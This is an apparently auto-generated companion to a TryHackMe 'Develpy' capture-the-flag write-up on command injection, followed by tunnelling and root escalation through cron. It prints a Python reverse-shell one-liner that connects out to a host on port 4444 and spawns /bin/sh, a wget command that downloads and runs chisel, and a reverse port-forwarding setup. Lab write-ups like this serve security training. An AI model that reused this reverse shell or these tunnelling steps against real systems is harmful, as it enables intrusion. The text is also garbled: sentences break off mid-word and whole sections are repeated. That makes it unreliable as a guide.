# Develpy

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-73C2632EC0F63CD1`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Develpy/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Develpy/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe Develpy room, there are tons of stuff that's worth learning! Without further ado, let's dive in.

## Concept

Welcome to my another writeup! In this TryHackMe Develpy room, there are tons of stuff that's worth learning! Without further ado, let's dive in.

## Objective

Reproduce the documented solution for Develpy and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Port 10000
- Port 10000 (command 2)
- Port 10000 (command 3)
- king to root

## Tools

nmap, wget, netcat, socat, python, strings, file

## Phases

### analysis: Port 10000

nc connection: Looks like this port is doing pinging a machine. Hmm... What if there is no input sanitization? We trigger a python error! Also, we did saw it's code a little bit: So, we can guess what it's doing:

Documented artifact:
┌──(root💀siunam)-[~/ctf/thm/ctf/Develpy]
└─# nc -nv $RHOSTS 10000
(UNKNOWN) [{target_ip}] 10000 (webmin) open

        Private 0days

 Please enther number of exploits to send??: 4

Exploit started, attacking target (tryhackme.com)...
Exploiting tryhackme internal network: beacons_seq=1 ttl=1337 time=0.018 ms
Exploiting tryhackme internal network: beacons_seq=2 ttl=1337 time=0.052 ms
Exploiting tryhackme internal network: beacons_seq=3 ttl=1337 time=0.098 ms
Exploiting tryhackme internal network: beacons_seq=4 ttl=1337 time=0.02 ms

### analysis: Port 10000 (command 2)

nc connection: Looks like this port is doing pinging a machine. Hmm... What if there is no input sanitization? We trigger a python error! Also, we did saw it's code a little bit: So, we can guess what it's doing:

Documented artifact:
┌──(root💀siunam)-[~/ctf/thm/ctf/Develpy]
└─# nc -nv $RHOSTS 10000
(UNKNOWN) [{target_ip}] 10000 (webmin) open

        Private 0days

 Please enther number of exploits to send??: 1'
Traceback (most recent call last):
  File "./exploit.py", line 6, in 
    num_exploits = int(input(' Please enther number of exploits to send??: '))
  File "", line 1
    1'
     ^
SyntaxError: EOL while scanning string literal

### analysis: Port 10000 (command 3)

nc connection: Looks like this port is doing pinging a machine. Hmm... What if there is no input sanitization? We trigger a python error! Also, we did saw it's code a little bit: So, we can guess what it's doing:

```py
num_exploits = int(input(' Please enther number of exploits to send??: '))
```

### analysis: king to root

In listing all listening ports via netstat, we can see that port 8080 is open on localhost: Let's do a local port forwarding via chisel: Transfer chisel to the target machine: Setup a server listener on port 8888: Connect to the server listener via client mode: Nmap the port: Looks like it's a HTTP service! Let's go to http://localhost:8001 to see what is it: A website's backend written in python... Maybe django or flask? Anyways, it has a upload function! Maybe we can upload a python reverse sh

Documented artifact:
┌──(root💀siunam)-[/opt/chisel]
└─# python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

king@ubuntu:~$ wget http://{target_ip}/chiselx64 -O /tmp/chisel;chmod +x /tmp/chisel

**Expected:** king@ubuntu:~$ netstat -tunlp
[...]
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 127.0.0.1:8080          0.0.0.0:*               LISTEN      -
...
┌──(root💀siunam)-[/opt/chisel]
└─# ./chiselx64 server -p 8888 --reverse
...
king@ubuntu:~$ /tmp/chisel client {target_ip}:8888 R:8001:127.0.0.1:8080
...
┌──(root💀siunam)-[~/ctf/thm/ctf/Develpy]
└─# nmap -sT -T4 -sC -sV -p8001 127.0.0.1
[...]
PORT     STATE SERVICE      VERSION
8001/tcp open  vcom-tunnel?
| fingerprint-strings: 
|   FourOhFourRequest: 
|     HTTP/1.1 404 Not Found
|     Date: Mon, 05 Sep 2022 09:55:01 GMT
|     Server: WSGIServer/0.2 CPython/3.5.2
|     Content-Type: text/html
|     Content-Length: 101
|     X-Frame-Options: SAMEORIGIN
|     Not FoundThe requested URL /nice ports,/Trinity.txt.bak was not found on this server.
|   GetRequest: 
|     HTTP/1.1 200 OK
[...]
...
# m h dom mon dow user	command
[...]
*  *	* * *	king	cd /home/king/ && bash run.sh
*  *	* * *	root	cd /home/king/ && bash root.sh
*  *	* * *	root	cd /root/company && bash run.sh
...
king@ubuntu:~$ /tmp/pspy
[...]
2022/09/05 03:18:01 CMD: UID=0    PID=3255   | pytho

### analysis: king to root (command 2)

In listing all listening ports via netstat, we can see that port 8080 is open on localhost: Let's do a local port forwarding via chisel: Transfer chisel to the target machine: Setup a server listener on port 8888: Connect to the server listener via client mode: Nmap the port: Looks like it's a HTTP service! Let's go to http://localhost:8001 to see what is it: A website's backend written in python... Maybe django or flask? Anyways, it has a upload function! Maybe we can upload a python reverse sh

```py
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{target_ip}",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

**Expected:** king@ubuntu:~$ netstat -tunlp
[...]
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 127.0.0.1:8080          0.0.0.0:*               LISTEN      -
...
┌──(root💀siunam)-[/opt/chisel]
└─# ./chiselx64 server -p 8888 --reverse
...
king@ubuntu:~$ /tmp/chisel client {target_ip}:8888 R:8001:127.0.0.1:8080
...
┌──(root💀siunam)-[~/ctf/thm/ctf/Develpy]
└─# nmap -sT -T4 -sC -sV -p8001 127.0.0.1
[...]
PORT     STATE SERVICE      VERSION
8001/tcp open  vcom-tunnel?
| fingerprint-strings: 
|   FourOhFourRequest: 
|     HTTP/1.1 404 Not Found
|     Date: Mon, 05 Sep 2022 09:55:01 GMT
|     Server: WSGIServer/0.2 CPython/3.5.2
|     Content-Type: text/html
|     Content-Length: 101
|     X-Frame-Options: SAMEORIGIN
|     Not FoundThe requested URL /nice ports,/Trinity.txt.bak was not found on this server.
|   GetRequest: 
|     HTTP/1.1 200 OK
[...]
...
# m h dom mon dow user	command
[...]
*  *	* * *	king	cd /home/king/ && bash run.sh
*  *	* * *	root	cd /home/king/ && bash root.sh
*  *	* * *	root	cd /root/company && bash run.sh
...
king@ubuntu:~$ /tmp/pspy
[...]
2022/09/05 03:18:01 CMD: UID=0    PID=3255   | pytho

### analysis: king to root (command 3)

In listing all listening ports via netstat, we can see that port 8080 is open on localhost: Let's do a local port forwarding via chisel: Transfer chisel to the target machine: Setup a server listener on port 8888: Connect to the server listener via client mode: Nmap the port: Looks like it's a HTTP service! Let's go to http://localhost:8001 to see what is it: A website's backend written in python... Maybe django or flask? Anyways, it has a upload function! Maybe we can upload a python reverse sh

```bash
python /root/company/media/*.py
```

**Expected:** king@ubuntu:~$ netstat -tunlp
[...]
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 127.0.0.1:8080          0.0.0.0:*               LISTEN      -
...
┌──(root💀siunam)-[/opt/chisel]
└─# ./chiselx64 server -p 8888 --reverse
...
king@ubuntu:~$ /tmp/chisel client {target_ip}:8888 R:8001:127.0.0.1:8080
...
┌──(root💀siunam)-[~/ctf/thm/ctf/Develpy]
└─# nmap -sT -T4 -sC -sV -p8001 127.0.0.1
[...]
PORT     STATE SERVICE      VERSION
8001/tcp open  vcom-tunnel?
| fingerprint-strings: 
|   FourOhFourRequest: 
|     HTTP/1.1 404 Not Found
|     Date: Mon, 05 Sep 2022 09:55:01 GMT
|     Server: WSGIServer/0.2 CPython/3.5.2
|     Content-Type: text/html
|     Content-Length: 101
|     X-Frame-Options: SAMEORIGIN
|     Not FoundThe requested URL /nice ports,/Trinity.txt.bak was not found on this server.
|   GetRequest: 
|     HTTP/1.1 200 OK
[...]
...
# m h dom mon dow user	command
[...]
*  *	* * *	king	cd /home/king/ && bash run.sh
*  *	* * *	root	cd /home/king/ && bash root.sh
*  *	* * *	root	cd /root/company && bash run.sh
...
king@ubuntu:~$ /tmp/pspy
[...]
2022/09/05 03:18:01 CMD: UID=0    PID=3255   | pytho

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Develpy/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Develpy/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
